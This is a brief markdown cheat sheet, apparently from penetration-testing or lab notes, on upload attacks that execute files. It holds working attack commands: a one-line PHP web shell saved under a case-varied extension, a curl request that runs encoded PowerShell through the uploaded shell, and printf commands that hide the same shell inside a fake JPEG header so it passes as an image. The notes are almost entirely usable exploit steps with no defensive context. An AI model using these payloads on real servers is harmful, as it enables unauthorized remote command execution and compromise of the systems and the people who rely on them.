- Using executable files
	- Case - 1
		- [ ] `echo '<?php system($_GET["cmd"]); ?>' > shell.pHP`
		- [ ] `pwsh`
		- [ ] `curl "http://192.168.207.189/meteor/uploads/shell.pHP?cmd=powershell -enc <base64>"`
	- Case - 2
		```
		printf '\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00' > shell.php.jpg
printf '<?php system($_GET["cmd"]); ?>' >> shell.php.jpg
printf '\xff\xd9' >> shell.php.jpg
		```